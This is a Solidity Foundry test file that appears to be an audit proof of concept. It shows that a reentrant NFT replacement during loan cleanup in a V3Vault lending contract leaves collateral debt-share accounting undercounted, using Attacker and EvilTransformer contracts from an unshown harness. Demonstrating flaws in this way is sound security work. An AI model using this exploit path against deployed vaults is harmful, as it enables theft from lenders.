// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

import "../src/V3Vault.sol";
import "../src/interfaces/IVault.sol";
import "@openzeppelin/contracts/utils/math/SafeCast.sol"; // ensure path resolves like target
import "v3-periphery/interfaces/INonfungiblePositionManager.sol";
import "permit2/interfaces/IPermit2.sol";
import "../src/interfaces/IInterestRateModel.sol";
import "../src/interfaces/IV3Oracle.sol";

import "../src/mocks/Harness.sol";

contract ReentrancyTest is Test {
    V3Vault vault;
    MockAsset asset;
    MockPositionManager nft;
    MockOracle oracle;
    MockRateModel irm;
    Attacker attacker;
    EvilTransformer transformer;

    address tokenA = address(0xA11CE);
    address tokenB = address(0xB0B0B0);
    address bufferOwner = address(0xBFFE);

    uint256 constant ATTACKER_DEBT = 1000e18;
    uint256 constant BUFFER_DEBT = 2000e18;

    function setUp() public {
        asset = new MockAsset();
        nft = new MockPositionManager(tokenA, tokenB);
        oracle = new MockOracle();
        irm = new MockRateModel();

        vault = new V3Vault(
            "Vault",
            "VLT",
            address(asset),
            INonfungiblePositionManager(address(nft)),
            IInterestRateModel(address(irm)),
            IV3Oracle(address(oracle)),
            IPermit2(address(0))
        );

        // generous limits, no interest, high collateral value
        vault.setLimits(0, 1e30, 1e30, 1e30, 1e30);
        uint32 cf = uint32((2 ** 32) / 2);
        vault.setTokenConfig(tokenA, cf, type(uint32).max);
        vault.setTokenConfig(tokenB, cf, type(uint32).max);

        // lending liquidity (this test contract is the lender)
        asset.mint(address(this), 100000e18);
        asset.approve(address(vault), type(uint256).max);
        vault.deposit(100000e18, address(this));

        // whitelisted transformer that will push replacement token 11
        transformer = new EvilTransformer(INonfungiblePositionManager(address(nft)), address(vault), 11);
        nft.mintTo(address(transformer), 11);
        vault.setTransformer(address(transformer), true);

        // attacker loan on token 10, reentry token 12
        attacker = new Attacker(IVault(address(vault)), INonfungiblePositionManager(address(nft)), 10, 12);
        nft.mintTo(address(attacker), 10);
        nft.mintTo(address(attacker), 12);
        attacker.initLoan(ATTACKER_DEBT);

        // buffer loan on token 20 so collateral decrements never underflow
        nft.mintTo(bufferOwner, 20);
        vm.prank(bufferOwner);
        vault.create(20, bufferOwner);
        vm.prank(bufferOwner);
        vault.borrow(20, BUFFER_DEBT);
    }

    // Non-proof: before any exploit the collateral config for tokenA equals the
    // real total of debt shares of the live loans that use tokenA as collateral.
    function test_preExploitAccountingConsistent() public {
        (,, uint192 shares) = vault.tokenConfigs(tokenA);
        uint256 realDebtShares = vault.loans(10) + vault.loans(20);
        assertEq(uint256(shares), realDebtShares);
    }

    // Proof: a reentrant nested onERC721Received replacement (via the NFT return
    // inside _cleanupLoan) leaves the attacker's copied debt shares (now on token
    // 12) uncredited in tokenConfigs[tokenA].totalDebtShares, so the collateral
    // config UNDER-counts the real debt backed by tokenA. On a patched contract
    // the config equals the real total and this assertLt fails.
    function test_reentrancyUndercountsCollateralDebtShares() public {
        attacker.attack(address(transformer));

        (,, uint192 afterShares) = vault.tokenConfigs(tokenA);
        uint256 realDebtShares = vault.loans(12) + vault.loans(20);

        assertLt(uint256(afterShares), realDebtShares);
    }
}
